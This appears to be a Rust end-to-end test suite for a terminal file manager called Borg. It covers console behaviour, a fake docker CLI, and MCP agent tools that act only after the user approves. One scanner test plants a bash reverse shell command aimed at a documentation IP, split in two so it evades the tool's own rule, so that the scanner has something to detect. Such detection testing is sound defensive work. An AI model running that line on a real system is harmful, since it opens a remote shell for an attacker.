        |s: &Snapshot| !panels_ready(s) && s.cursor().is_some_and(|(_, y)| s.lines()[usize::from(y)].trim() == "$");
    for (shell, _) in Shell::available() {
        let fixture = fixture()?;
        fixture.configure("return-to-panels = true\n")?;
        let mut app = start_with(&fixture, &format!("console-view-{}", shell.program()), shell)?;
        app.send("touch from-panels")?.send(keys::enter())?;
        app.wait_until("panel command finished", |s| {
            fixture.work().join("from-panels").exists() && panels_ready(s) && left_panel(s).contains("from-panels")
        })?;
        ensure!(panels_ready(&app.settle()?), "panel command has not returned to panels");
        app.send(keys::ctrl('o'))?;
        app.wait_until("console opened explicitly", |s| !panels_ready(s))?;
        for name in ["console-one", "console-two"] {
            app.send(format!("touch {name}"))?.send(keys::enter())?;
            app.wait_until("console command ran", |s| {
                fixture.work().join(name).exists() && s.contains(&format!("touch {name}")) && console_prompt(s)
            })?;
            ensure!(!panels_ready(&app.settle()?), "{} returned to panels after a console command", shell.program());
        }
        app.send("touch word left")?
            .send(keys::alt(KeyCode::Left))?
            .send("previous-")?
            .send(keys::alt(KeyCode::Right))?
            .send("-next")?
            .send(keys::enter())?;
        app.wait_until("Option arrows moved between words", |s| {
            fixture.work().join("previous-left-next").exists()
                && s.contains("touch word previous-left-next")
                && console_prompt(s)
        })?;
        ensure!(!fixture.work().join("left").exists());
        ensure!(!panels_ready(&app.settle()?));
        app.send("touch cancelled")?;
        app.wait_until("command typed before cancelling", |s| {
            s.cursor().is_some_and(|(_, y)| s.lines()[usize::from(y)].trim() == "$ touch cancelled")
        })?;
        app.send(keys::ctrl('c'))?;
        app.wait_until("cancelled command returned to prompt", console_prompt)?;
        ensure!(!panels_ready(&app.settle()?), "Ctrl-C at the console prompt changed the view");
        ensure!(!fixture.work().join("cancelled").exists());
        let running = interruptible("running");
        app.send(&running)?.send(keys::enter())?;
        app.wait_until("interruptible command started", |s| {
            fixture.work().join("running").exists() && s.contains(&running)
        })?;
        app.send(keys::ctrl('c'))?;
        app.wait_until("shell prompt returned after Ctrl-C", console_prompt)?;
        app.send("touch after-interrupt")?.send(keys::enter())?;
        app.wait_until("console accepted command after Ctrl-C", |_| fixture.work().join("after-interrupt").exists())?;
        ensure!(!panels_ready(&app.settle()?), "Ctrl-C on a running command changed the view");
        app.send(keys::ctrl('o'))?;
        app.wait_until("back to panels by request", panels_ready)?;
        app.send("touch panels-again")?.send(keys::enter())?;
        app.wait_until("panel return preference still applies", |s| {
            fixture.work().join("panels-again").exists() && panels_ready(s)
        })?;
    }
    Ok(())
}

#[test]
fn background_folder_sizes_keep_panels_usable_and_reuse_the_tree_cache() -> Result<()> {
    let fixture = fixture()?;
    fixture.file("alpha/inner/data", &"x".repeat(2_000_000))?;
    fixture.file("beta/data", &"x".repeat(1000))?;
    let mut app = start(&fixture, "background-sizes")?;
    let screen = app.wait_text("Alt-I Count sizes")?;
    ensure!(panels_ready(&screen));
    app.send(keys::alt(KeyCode::Char('i')))?;
    let screen = app.wait_text("Sizes measured")?;
    ensure!(panels_ready(&screen));
    ensure!(!screen.contains("Size tree:"));
    let screen = app.wait_until("directory rows contain measured sizes", |s| {
        left_panel(s).contains("~1.9M") && left_panel(s).contains("~1000")
    })?;
    ensure!(!screen.contains("Alt-I Stop sizes"));
    app.send(keys::ctrl('s'))?.send("alpha")?.send(keys::enter())?.send(keys::enter())?;
    app.wait_text("inner")?;
    app.wait_until("nested directory totals also persisted", |s| left_panel(s).contains("~1.9M"))?;
    app.send(keys::left())?;
    app.wait_until("returned to scan root", |s| panels_ready(s) && left_panel(s).contains("beta"))?;
    app.send(keys::alt(KeyCode::Char('D')))?;
    let screen = app.wait_text("Cached")?;
    ensure!(screen.contains("Size tree:"));
    Ok(())
}

/// A stand-in for the `docker` CLI: one Compose project with one container, a stats
/// stream, and a stop that the next listing reflects. It logs every call.
const FAKE_DOCKER: &str = r#"#!/bin/sh
here="$(dirname "$0")"
echo "$*" >> "$here/calls.log"
web=f00d000000000000000000000000000000000000000000000000000000000001
case "$1" in
context) echo fake-engine ;;
ps)
    if [ -f "$here/stopped" ]; then state=exited; status="Exited (0) 1 second ago"; else state=running; status="Up 5 minutes"; fi
    printf '{"id":"%s","name":"shop-web-1","image":"nginx:1.27","command":"\\"nginx\\"","created":"2026-10-22 09:00:00 +0000 UTC","state":"%s","status":"%s","ports":"","networks":"shop_default","project":"shop","service":"web","dir":"/srv/shop","files":"/srv/shop/compose.yaml"}\n' "$web" "$state" "$status"
    ;;
stats)
    while :; do
        printf '\033[H{"BlockIO":"1MB / 0B","CPUPerc":"12.50%%","Container":"%s","ID":"%s","MemPerc":"2%%","MemUsage":"200MiB / 8GiB","Name":"shop-web-1","NetIO":"1kB / 2kB","PIDs":"9"}\033[K\n\033[K\n\033[J' "$web" "$web"
        sleep 0.3
    done
    ;;
inspect) echo '{"started":"2026-10-22T09:00:01Z","finished":"0001-01-01T00:00:00Z","exit":0,"oom":false,"error":"","health":null,"restarts":0,"policy":"always","entrypoint":null,"cmd":["nginx"],"workdir":"","platform":"linux","mounts":[],"networks":{"shop_default":{"IPAddress":"172.18.0.4"}}}' ;;
stop) touch "$here/stopped" ;;
exec)
    if [ "$2" = "-i" ]; then
        # Writes a file in the container's filesystem, which lives in root/ beside this script.
        sh -c "$6" sh "$here/root$8"
        exit
    fi
    if [ "$2" = "-it" ]; then
        # Run Borg's own start-up script with its environment, as a container would.
        shift 2
        while [ "$1" = "-e" ] || [ "$1" = "-w" ]; do
            if [ "$1" = "-e" ]; then export "$2"; else cd "$2" || exit 1; fi
            shift 2
        done
        shift
        PS1='box$ '
        export PS1
        exec "$@"
    fi
    case "$3" in
    sh)
        case "$5" in
        "cd --"*)
            case "$7" in
            /) printf '41ed/4096/1729600000/etc\n81a4/12/1729600001/motd\n/\n' ;;
            *) printf '/\n' ;;
            esac
            ;;
        "for p;"*)
            shift 6
            for p; do if [ "$p" = /motd ]; then printf '12/1729600001//motd\n'; fi; done
            ;;
        '[ -d'*) sh -c "$5" sh "$here/root$7" "$8" "$9" ;;
        esac
        ;;
    rm|mkdir) ;;
    *) echo "unexpected: $*" >&2; exit 1 ;;
    esac
    ;;
cp)
    case "$2" in
    "$web":*) if [ -d "$3" ]; then echo "welcome aboard" > "$3/$(basename "${2#*:}")"; else echo "welcome aboard" > "$3"; fi ;;
    esac
    ;;
*) echo "unexpected: $*" >&2; exit 1 ;;
esac
"#;

#[test]
fn docker_view_lists_containers_streams_stats_and_stops_one() -> Result<()> {
    let fixture = fixture()?;
    let bin = fixture.home().join("bin");
    fs::create_dir_all(&bin)?;
    let docker = bin.join("docker");
    fs::write(&docker, FAKE_DOCKER)?;
    fs::set_permissions(&docker, std::os::unix::fs::PermissionsExt::from_mode(0o755))?;
    let mut app = Session::builder(BORG, &fixture).path(&bin).label("docker").spawn()?;
    app.wait_text(READY)?;
    app.send(keys::alt(KeyCode::Char('c')))?;
    app.wait_text("Docker · fake-engine")?;
    app.wait_text("12.5")?;
    app.send(keys::down())?;
    app.wait_text("shop › web")?;
    app.wait_text("172.18.0.4")?;
    app.send(keys::key(KeyCode::Char('x')))?;
    app.wait_text("Stop web?")?;
    app.send(keys::enter())?;
    app.wait_text("Exited (0)")?;
    let calls = fs::read_to_string(bin.join("calls.log"))?;
    ensure!(calls.lines().any(|line| line.starts_with("stop f00d")), "the stop reached docker:\n{calls}");
    app.send(keys::ctrl('o'))?;
    app.wait_text("Borg console")?;
    app.send(keys::ctrl('o'))?;
    app.wait_text("Docker · fake-engine")?;
    app.send(keys::esc())?;
    app.wait_text(READY)?;
    Ok(())
}

#[test]
fn docker_files_open_in_a_panel_and_copy_both_ways() -> Result<()> {
    let fixture = fixture()?;
    let bin = fixture.home().join("bin");
    fs::create_dir_all(&bin)?;
    let docker = bin.join("docker");
    fs::write(&docker, FAKE_DOCKER)?;
    fs::set_permissions(&docker, std::os::unix::fs::PermissionsExt::from_mode(0o755))?;
    let mut app = Session::builder(BORG, &fixture).path(&bin).label("docker-files").spawn()?;
    app.wait_text(READY)?;
    app.send(keys::alt(KeyCode::Char('c')))?;
    app.wait_text("shop")?;
    app.send(keys::down())?;
    app.wait_text("shop › web")?;
    app.send(keys::key(KeyCode::Char('f')))?;
    app.wait_text("▣ shop-web-1")?;
    app.wait_text("motd")?;
    app.send(keys::down())?.send(keys::down())?.send(keys::f(5))?;
    app.wait_text("Copy")?;
    app.send(keys::enter())?;
    app.wait_text("Copied 1 file")?;
    ensure!(fs::read_to_string(fixture.work().join("motd"))? == "welcome aboard\n", "the file reached the host");
    app.send(keys::tab())?.send(keys::key(KeyCode::End))?.send(keys::f(5))?;
    app.wait_text("Copy")?;
    app.send(keys::enter())?;
    app.wait_until("copied into the container", |_| {
        fs::read_to_string(bin.join("calls.log"))
            .is_ok_and(|calls| calls.lines().any(|l| l.starts_with("cp ") && l.ends_with(":/")))
    })?;
    app.wait_text("Copied 1 file")?;

    // motd is in both places now: copying it in asks, and Skip leaves the container's copy.
    app.send(keys::key(KeyCode::Home))?.send(keys::ctrl('s'))?.send("motd")?.send(keys::enter())?;
    app.send(keys::f(5))?;
    app.wait_text("Copy")?;
    app.send(keys::enter())?;
    app.wait_text("Already exists")?;
    app.send("s")?;
    app.wait_text("1 skipped")?;
    let calls = fs::read_to_string(bin.join("calls.log"))?;
    ensure!(
        !calls.lines().any(|l| l.starts_with("cp ") && l.contains("/motd f00d")),
        "the skipped file stayed:\n{calls}"
    );

    // Copying it out again asks too, and Keep both saves it under a new name.
    app.send(keys::tab())?.send(keys::key(KeyCode::Home))?.send(keys::down())?.send(keys::down())?.send(keys::f(5))?;
    app.wait_text("Copy")?;
    app.send(keys::enter())?;
    app.wait_text("Already exists")?;
    app.send("k")?;
    app.wait_until("kept both", |_| fixture.work().join("motd (2)").exists())?;
    ensure!(fs::read_to_string(fixture.work().join("motd"))? == "welcome aboard\n");

    app.send(keys::key(KeyCode::Home))?.send(keys::enter())?;
    app.wait_gone("▣ shop-web-1")?;
    app.wait_text("6 items")?;
    Ok(())
}

#[test]
fn docker_shell_runs_beside_the_list_and_stays_open_in_the_background() -> Result<()> {
    let fixture = fixture()?;
    let bin = fixture.home().join("bin");
    fs::create_dir_all(&bin)?;
    let docker = bin.join("docker");
    fs::write(&docker, FAKE_DOCKER)?;
    fs::set_permissions(&docker, std::os::unix::fs::PermissionsExt::from_mode(0o755))?;
    let mut app = Session::builder(BORG, &fixture).path(&bin).size(140, 30).label("docker-shell").spawn()?;
    app.wait_text(READY)?;
    app.send(keys::alt(KeyCode::Char('c')))?;
    app.wait_text("shop")?;
    app.send(keys::down())?;
    app.wait_text("shop › web")?;
    app.send(keys::key(KeyCode::Char('e')))?;
    app.wait_text("shop-web-1  $")?;
    app.wait_text("Keys go to the shell in web")?;
    app.send("echo inside-$((6*7))\r")?;
    app.wait_text("inside-42")?;
    app.send(keys::alt(KeyCode::Char('1')))?;
    app.wait_text("nginx:1.27")?;
    app.send(keys::alt(KeyCode::Char('2')))?;
    app.wait_text("inside-42")?;
    app.wait_text("Keys go to the shell in web")?;
    app.send(keys::alt(KeyCode::Char('c')))?;
    app.wait_text("S Start")?;
    app.wait_text("›_")?;
    app.send(keys::esc())?;
    app.wait_text("Alt-C Docker · 1 shell")?;
    app.send(keys::f(10))?;
    app.wait_text("A container shell is open")?;
    Ok(())
}

fn fake_docker(fixture: &Fixture) -> Result<std::path::PathBuf> {
    let bin = fixture.home().join("bin");
    fs::create_dir_all(&bin)?;
    let docker = bin.join("docker");
    fs::write(&docker, FAKE_DOCKER)?;
    fs::set_permissions(&docker, std::os::unix::fs::PermissionsExt::from_mode(0o755))?;
    Ok(bin)
}

fn browse_web(app: &mut Session) -> Result<()> {
    app.send(keys::alt(KeyCode::Char('c')))?;
    app.wait_text("shop")?;
    app.send(keys::down())?;
    app.wait_text("shop › web")?;
    app.send(keys::key(KeyCode::Char('f')))?;
    app.wait_text("▣ shop-web-1")?;
    Ok(())
}

#[test]
fn the_command_line_follows_a_container_panel_when_enabled() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("return-to-panels = true\n")?;
    let bin = fake_docker(&fixture)?;
    let mut app = Session::builder(BORG, &fixture).path(&bin).size(120, 30).label("docker-console").spawn()?;
    app.wait_text(READY)?;
    browse_web(&mut app)?;
    app.wait_until("the container's prompt", |s| prompt(s).contains(" shop-web-1  $"))?;
    app.send("echo inside-$((6*7))\r")?;
    app.pump(std::time::Duration::from_millis(800))?;
    app.wait_until("the command finishes and the panels return", |s| {
        s.contains("▣ shop-web-1") && s.contains("motd") && prompt(s).trim_end().ends_with('$')
    })?;
    app.send(keys::ctrl('o'))?;
    let console = app.wait_text("shop-web-1 console")?;
    ensure!(console.contains("inside-42"), "Ctrl-O shows the container's output\n{}", console.text());
    app.send(keys::ctrl('o'))?.send(keys::tab())?;
    app.wait_until("the host's prompt", |s| prompt(s).starts_with('$'))?;
    app.send(keys::ctrl('o'))?;
    let host = app.wait_text("Borg console")?;
    ensure!(!host.contains("inside-42"), "the host's console has its own output\n{}", host.text());
    Ok(())
}

#[test]
fn the_host_command_line_waits_for_a_host_panel_when_it_does_not_follow() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("[plugins]\ndocker-console = false\n")?;
    let bin = fake_docker(&fixture)?;
    let mut app = Session::builder(BORG, &fixture).path(&bin).size(120, 30).label("docker-host-line").spawn()?;
    app.wait_text(READY)?;
    browse_web(&mut app)?;
    app.wait_text("⌂ host")?;
    app.send("echo nope\r")?;
    app.wait_text("This command line runs on the client")?;
    ensure!(!app.snapshot().contains("Borg console"), "nothing ran");
    Ok(())
}

/// `borg mcp`, as an agent starts it, talking MCP over stdio to the borg open on the machine.
struct Mcp {
    child: std::process::Child,
    input: std::process::ChildStdin,
    /// Its answers, a line each, read on a thread so a request can stop waiting.
    output: std::sync::mpsc::Receiver<String>,
    next: u64,
}

impl Mcp {
    fn start(fixture: &Fixture) -> Result<Self> {
        Self::start_with_path(fixture, Path::new(""))
    }

    /// Starts `borg mcp` with `dir` ahead of `PATH`, where a fake `docker` may be.
    fn start_with_path(fixture: &Fixture, dir: &Path) -> Result<Self> {
        let path = std::env::join_paths(
            std::iter::once(dir.to_path_buf())
                .chain(std::env::split_paths(&std::env::var_os("PATH").unwrap_or_default())),
        )?;
        let child = std::process::Command::new(BORG)
            .arg("mcp")
            .env("PATH", path)
            .env("XDG_RUNTIME_DIR", fixture.runtime())
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()?;
        Ok(Self::talk(child))
    }

    /// Talks MCP over the piped stdin and stdout of `child`.
    fn talk(mut child: std::process::Child) -> Self {
        let input = child.stdin.take().unwrap();
        let answers = std::io::BufReader::new(child.stdout.take().unwrap());
        let (lines, output) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            use std::io::BufRead;
            for line in answers.lines().map_while(Result::ok) {
                if lines.send(line).is_err() {
                    break;
                }
            }
        });
        Self { child, input, output, next: 0 }
    }

    fn request(&mut self, method: &str, params: serde_json::Value) -> Result<serde_json::Value> {
        use std::io::Write;
        self.next += 1;
        let message = serde_json::json!({ "jsonrpc": "2.0", "id": self.next, "method": method, "params": params });
        writeln!(self.input, "{message}")?;
        let line = self
            .output
            .recv_timeout(MCP_ANSWER)
            .with_context(|| format!("borg mcp did not answer {method} within {MCP_ANSWER:?}"))?;
        let reply: serde_json::Value = serde_json::from_str(&line)?;
        ensure!(reply["id"] == self.next, "answers come back in order: {reply}");
        Ok(reply["result"].clone())
    }

    fn call(&mut self, tool: &str, arguments: serde_json::Value) -> Result<(bool, String)> {
        let result = self.request("tools/call", serde_json::json!({ "name": tool, "arguments": arguments }))?;
        Ok((result["isError"] == true, result["content"][0]["text"].as_str().unwrap_or_default().to_owned()))
    }
}

impl Drop for Mcp {
    fn drop(&mut self) {
        let _ = self.child.kill();
    }
}

#[test]
fn an_agent_searches_process_memory_only_after_the_user_approves() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "agent-memory")?;
    // Borg can always read its own memory, where the listing of the panels lives.
    let pid = app.process_id().context("borg's process")?;
    let mut mcp = Mcp::start(&fixture)?;
    mcp.request("initialize", serde_json::json!({ "protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": { "name": "test", "version": "1" } }))?;
    let tools = mcp.request("tools/list", serde_json::json!({}))?;
    ensure!(tools.to_string().contains("\"search_memory\""), "{tools}");
    let (error, text) = mcp.call("search_memory", serde_json::json!({ "pid": pid, "mode": "words" }))?;
    ensure!(error && text.contains("no mode words"), "{text}");

    let search = serde_json::json!({ "pid": pid, "mode": "strings", "query": "notes.txt" });
    let asking = std::thread::spawn({
        let search = search.clone();
        move || {
            let declined = mcp.call("search_memory", search);
            (mcp, declined)
        }
    });
    app.wait_text("Remote wants to search process memory")?;
    app.wait_text(&format!("PID {pid}"))?;
    decline(&mut app)?;
    let (mut mcp, declined) = asking.join().unwrap();
    let (error, text) = declined?;
    ensure!(error && text.contains("declined"), "{text}");

    let asking = std::thread::spawn(move || {
        let found = mcp.call("search_memory", search);
        (mcp, found)
    });
    app.wait_text("Remote wants to search process memory")?;
    approve(&mut app)?;
    let (mut mcp, found) = asking.join().unwrap();
    let (error, text) = found?;
    ensure!(!error && text.contains("different strings") && text.contains("notes.txt"), "{text}");
    // The process stays approved: the next search does not ask.
    let (error, text) = mcp.call("search_memory", serde_json::json!({ "pid": pid, "query": "notes", "limit": 3 }))?;
    ensure!(!error && text.contains(&format!("(PID {pid})")), "{text}");
    Ok(())
}

#[test]
fn an_agent_scans_files_at_once_and_a_process_only_after_the_user_approves() -> Result<()> {
    let fixture = fixture()?;
    let rules = fixture.config().join("rules");
    fs::create_dir_all(&rules)?;
    fs::write(rules.join("notes.yar"), "rule notes_marker { strings: $a = \"scan-e2e-marker\" condition: $a }")?;
    let mut app = start(&fixture, "agent-scan")?;
    let drop = fixture.work().join("drop");
    fs::create_dir_all(&drop)?;
    // Put together from parts, so this file does not match Borg's rule for reverse shells.
    fs::write(drop.join(".run.sh"), ["bash -i >& /dev", "/tcp/192.0.2.1/4444 0>&1\n"].concat())?;
    fs::write(drop.join("notes.md"), "scan-e2e-marker")?;
    let pid = app.process_id().context("borg's process")?;
    let mut mcp = Mcp::start(&fixture)?;
    mcp.request("initialize", serde_json::json!({ "protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": { "name": "test", "version": "1" } }))?;
    let tools = mcp.request("tools/list", serde_json::json!({}))?;
    ensure!(tools.to_string().contains("\"scan\""), "{tools}");
    let (error, text) = mcp.call("scan", serde_json::json!({}))?;
    ensure!(error && text.contains("needs a path"), "{text}");
    let (error, text) = mcp.call("scan", serde_json::json!({ "path": "drop", "rules": "rule broken {" }))?;
    ensure!(error && text.contains("rules do not compile: inline:1:"), "{text}");

    let (error, text) = mcp.call("scan", serde_json::json!({ "path": "drop" }))?;
    ensure!(!error && text.contains("2 files read") && text.contains("· finished\n"), "{text}");
    ensure!(text.contains("1. alert · rule_match · rule reverse_shell from borg\n"), "{text}");
    ensure!(text.contains(&format!("file: {}", drop.join(".run.sh").display())), "{text}");
    ensure!(text.contains(&format!("rule notes_marker from {}", rules.join("notes.yar").display())), "{text}");
    let mine =
        serde_json::json!({ "path": "drop", "rules": "rule mine { strings: $a = \"e2e-marker\" condition: $a }" });
    let (error, text) = mcp.call("scan", mine)?;
    ensure!(!error && text.contains("rule mine from inline") && !text.contains("reverse_shell"), "{text}");

    // The rule's own text is in Borg's memory, as the call that carries it.
    let scan = serde_json::json!({ "pid": pid, "check": "rules", "rules": "rule seen { strings: $a = \"borg-scan-e2e-7c1\" condition: $a }" });
    let asking = std::thread::spawn({
        let scan = scan.clone();
        move || {
            let declined = mcp.call("scan", scan);
            (mcp, declined)
        }
    });
    app.wait_text("Remote wants to scan process memory")?;
    app.wait_text(&format!("PID {pid}"))?;
    app.wait_text("the agent's own rules, shown below")?;
    decline(&mut app)?;
    let (mut mcp, declined) = asking.join().unwrap();
    let (error, text) = declined?;
    ensure!(error && text.contains("declined"), "{text}");

    let asking = std::thread::spawn(move || {
        let found = mcp.call("scan", scan);
        (mcp, found)
    });
    app.wait_text("Remote wants to scan process memory")?;
    approve(&mut app)?;
    let (mut mcp, found) = asking.join().unwrap();
    let (error, text) = found?;
    ensure!(
        !error && text.starts_with(&format!("borg (PID {pid})\n")) && text.contains("rule seen from inline"),
        "{text}"
    );
    // One approval covers searching the process too.
    let (error, text) =
        mcp.call("search_memory", serde_json::json!({ "pid": pid, "query": "borg-scan-e2e", "limit": 3 }))?;
    ensure!(!error && text.contains(&format!("(PID {pid})")), "{text}");
    Ok(())
}

/// A capture file holding one DNS question for example.com, from a documentation address to
/// its resolver.
fn dns_capture() -> Vec<u8> {
    let mut question = vec![0x12, 0x34, 0x01, 0x00, 0, 1, 0, 0, 0, 0, 0, 0];
    question.extend(b"\x07example\x03com\x00");
    question.extend([0, 1, 0, 1]);
    let mut udp = Vec::new();
    udp.extend(53_001u16.to_be_bytes());
    udp.extend(53u16.to_be_bytes());
    udp.extend((8 + question.len() as u16).to_be_bytes());
    udp.extend([0, 0]);
    udp.extend(question);
    let mut ip = vec![0x45, 0];
    ip.extend((20 + udp.len() as u16).to_be_bytes());
    ip.extend([0, 1, 0x40, 0, 64, 17, 0, 0, 192, 0, 2, 10, 192, 0, 2, 1]);
    ip.extend(udp);
    let mut frame = vec![0x02, 0, 0, 0, 0, 1, 0x02, 0, 0, 0, 0, 2, 0x08, 0];
    frame.extend(ip);
    let mut file = Vec::new();
    for word in [0xa1b2_c3d4u32, 0x0004_0002, 0, 0, 65_535, 1, 100, 0, frame.len() as u32, frame.len() as u32] {
        file.extend(word.to_le_bytes());
    }
    file.extend(frame);
    file
}

#[test]
fn an_agent_captures_only_after_the_user_approves_and_reads_saved_captures() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "agent-capture")?;
    fs::write(fixture.work().join("dns.pcap"), dns_capture())?;
    let mut mcp = Mcp::start(&fixture)?;
    mcp.request("initialize", serde_json::json!({ "protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": { "name": "test", "version": "1" } }))?;
    let tools = mcp.request("tools/list", serde_json::json!({}))?;
    ensure!(tools.to_string().contains("\"capture\""), "{tools}");
    let (error, text) = mcp.call("capture", serde_json::json!({ "port": 53, "pid": 1 }))?;
    ensure!(error && text.contains("one scope"), "{text}");
    let (error, text) = mcp.call("capture", serde_json::json!({ "folder": "missing" }))?;
    ensure!(error && text.contains("is not a folder"), "{text}");

    let asking = std::thread::spawn(move || {
        let capture = serde_json::json!({ "interface": "lo0", "port": 53, "transport": "udp", "seconds": 10 });
        let declined = mcp.call("capture", capture);
        (mcp, declined)
    });
    app.wait_text("Remote wants to capture traffic")?;
    app.wait_text("UDP port 53 and its connections")?;
    app.wait_text("Duration: 10 s")?;
    decline(&mut app)?;
    let (mut mcp, declined) = asking.join().unwrap();
    let (error, text) = declined?;
    ensure!(error && text.contains("declined"), "{text}");

    let (error, text) = mcp.call("read", serde_json::json!({ "path": "dns.pcap" }))?;
    ensure!(
        !error && text.starts_with("Capture · packets: 1 · ") && text.contains("Protocols by packet: DNS 1\n"),
        "{text}"
    );
    ensure!(text.contains("192.0.2.1:53") && text.contains("example.com"), "the connection and what it asked: {text}");
    let (error, text) = mcp.call("read", serde_json::json!({ "path": "dns.pcap", "packet": 1 }))?;
    ensure!(
        !error && text.starts_with("Packet 1 of 1: DNS A example.com\n") && text.contains("\nBytes:\n0000  "),
        "{text}"
    );
    let (error, text) = mcp.call("read", serde_json::json!({ "path": "dns.pcap", "packet": 2 }))?;
    ensure!(error && text.contains("no packet 2"), "{text}");
    let (error, text) = mcp.call("read", serde_json::json!({ "path": "notes.txt", "packet": 1 }))?;
    ensure!(error && text.contains("is not a capture"), "{text}");
    Ok(())
}

#[test]
fn an_agent_sees_reads_shows_and_changes_only_what_the_user_approves() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "agent")?;
    let mut mcp = Mcp::start(&fixture)?;
    let init = mcp.request("initialize", serde_json::json!({ "protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": { "name": "test", "version": "1" } }))?;
    ensure!(init["serverInfo"]["name"] == "borg", "{init}");
    let tools = mcp.request("tools/list", serde_json::json!({}))?;
    let names: Vec<&str> = tools["tools"].as_array().unwrap().iter().filter_map(|t| t["name"].as_str()).collect();
    ensure!(
        [
            "screen",
            "read",
            "show",
            "write",
            "edit",
            "run",
            "type",
            "list_sessions",
            "use_session",
            "list_remote_sessions",
            "approval_mode"
        ]
        .iter()
        .all(|name| names.contains(name)),
        "{names:?}"
    );
    app.wait_text("Remote connected to Borg")?;

    let (error, screen) = mcp.call("screen", serde_json::json!({}))?;
    ensure!(!error && screen.contains("Active panel: left") && screen.contains("highlighted: .."), "{screen}");
    let (_, notes) = mcp.call("read", serde_json::json!({ "path": "notes.txt" }))?;
    ensure!(notes.ends_with("lines 1–1 of 1\n     1\thello\n"), "{notes}");
    let (_, listing) = mcp.call("read", serde_json::json!({ "path": "alpha" }))?;
    ensure!(listing.contains("inner/") && listing.contains("one.txt  2 bytes"), "{listing}");
    let (_, here) = mcp.call("read", serde_json::json!({}))?;
    ensure!(here.lines().next().is_some_and(|line| line.contains("/work (")), "the active folder: {here}");
    let (error, processes) =
        mcp.call("read", serde_json::json!({ "source": "processes", "sort": "cpu", "limit": 3 }))?;
    let rows = processes
        .lines()
        .skip(2)
        .filter(|line| line.split_whitespace().next().is_some_and(|pid| pid.parse::<u32>().is_ok()));
    ensure!(!error && processes.starts_with("CPU ") && rows.count() == 3, "{processes}");
    let (error, text) = mcp.call("read", serde_json::json!({ "path": "notes.txt", "lines": "x" }))?;
    ensure!(error && text.contains("not like 120-180"), "{text}");

    mcp.call("show", serde_json::json!({ "path": "alpha/one.txt" }))?;
    let (_, screen) = mcp.call("screen", serde_json::json!({}))?;
    ensure!(
        screen.contains("right panel: ") && screen.contains("/work/alpha\n  highlighted: one.txt"),
        "the reveal is done when it answers:\n{screen}"
    );

    // A new file shows whole, scrolling through its lines, before the user approves it.
    let content: String = (1..=100).map(|n| format!("step {n}\n")).collect();
    let asking = std::thread::spawn(move || {
        let created = mcp.call("write", serde_json::json!({ "path": "plan.txt", "content": content }));
        (mcp, created)
    });
    app.wait_text("Remote wants to create")?;
    app.wait_text("of 100")?;
    app.send(keys::key(KeyCode::End))?;
    app.wait_text("100 + step 100")?;
    approve(&mut app)?;
    let (mut mcp, created) = asking.join().unwrap();
    let (error, text) = created?;
    ensure!(!error && text.contains("Created") && text.contains("plan.txt (100 lines)"), "{text}");
    ensure!(fs::read_to_string(fixture.work().join("plan.txt"))?.ends_with("step 100\n"));

    // An edit shows as a diff; one whose text is not in the file fails without asking.
    let (error, text) = mcp.call("edit", serde_json::json!({ "path": "plan.txt", "old": "step 999", "new": "x" }))?;
    ensure!(error && text.contains("was not found"), "{text}");
    let (error, text) = mcp.call("edit", serde_json::json!({ "path": "plan.txt", "old": "step 5", "new": "x" }))?;
    ensure!(error && text.contains("matches 11 places"), "{text}");
    let asking = std::thread::spawn(move || {
        let edited =
            mcp.call("edit", serde_json::json!({ "path": "plan.txt", "old": "step 50\n", "new": "step fifty\n" }));
        (mcp, edited)
    });
    app.wait_text("Remote wants to edit")?;
    app.wait_until("the diff", |s| s.contains("50 - step 50") && s.contains("50 + step fifty"))?;
    approve(&mut app)?;
    let (mut mcp, edited) = asking.join().unwrap();
    ensure!(!edited?.0, "the edit is written");
    ensure!(fs::read_to_string(fixture.work().join("plan.txt"))?.contains("step 49\nstep fifty\nstep 51\n"));

    // Typed text waits at the prompt: only the user's Enter runs it.
    let (error, text) = mcp.call("type", serde_json::json!({ "text": "touch typed-by-claude" }))?;
    ensure!(!error && text.contains("nothing ran"), "{text}");
    app.wait_until("the text at the prompt", |s| prompt(s).contains("touch typed-by-claude"))?;
    let (_, screen) = mcp.call("screen", serde_json::json!({}))?;
    ensure!(
        screen.contains("looking at the panels")
            && screen.contains("at its prompt, with \"touch typed-by-claude\" typed there")
            && screen.contains("The screen as the user sees it")
            && screen.contains("notes.txt"),
        "screen shows what is typed and the screen itself:\n{screen}"
    );
    app.pump(std::time::Duration::from_millis(300))?;
    ensure!(!fixture.work().join("typed-by-claude").exists(), "typing runs nothing");
    app.send(keys::enter())?;
    app.wait_until("the user ran it", |_| fixture.work().join("typed-by-claude").exists())?;
    app.send(keys::ctrl('o'))?;
    app.wait_text("6 items")?;

    // A command waits for the user: n declines it, y types it into Borg's console. The
    // dialog shows over the console too, where the user may be.
    app.send(keys::ctrl('o'))?;
    app.wait_text("Borg console")?;
    let (_, screen) = mcp.call("screen", serde_json::json!({}))?;
    ensure!(
        screen.contains("looking at Borg's console") && screen.contains("$ touch typed-by-claude"),
        "screen knows the console shows, and what it shows:\n{screen}"
    );
    let mut declined = Mcp::start(&fixture)?;
    declined.request("initialize", serde_json::json!({ "protocolVersion": "2025-06-18" }))?;
    let asking = std::thread::spawn(move || declined.call("run", serde_json::json!({ "command": "touch nope" })));
    app.wait_until("the dialog over the console", |s| s.contains("Remote wants to run") && s.contains("Borg console"))?;
    app.checkpoint("approval-over-console")?;
    decline(&mut app)?;
    let (error, text) = asking.join().unwrap()?;
    ensure!(error && text.contains("declined") && !fixture.work().join("nope").exists(), "{text}");

    let asking = std::thread::spawn(move || {
        mcp.call("run", serde_json::json!({ "command": "echo from-claude > made.txt; echo done-$((6*7))" }))
    });
    app.wait_text("echo from-claude > made.txt; echo done-$((6*7))")?;
    approve(&mut app)?;
    let (error, text) = asking.join().unwrap()?;
    ensure!(!error && text == "exit 0\ndone-42\n", "{text:?}");
    ensure!(fs::read_to_string(fixture.work().join("made.txt"))? == "from-claude\n");
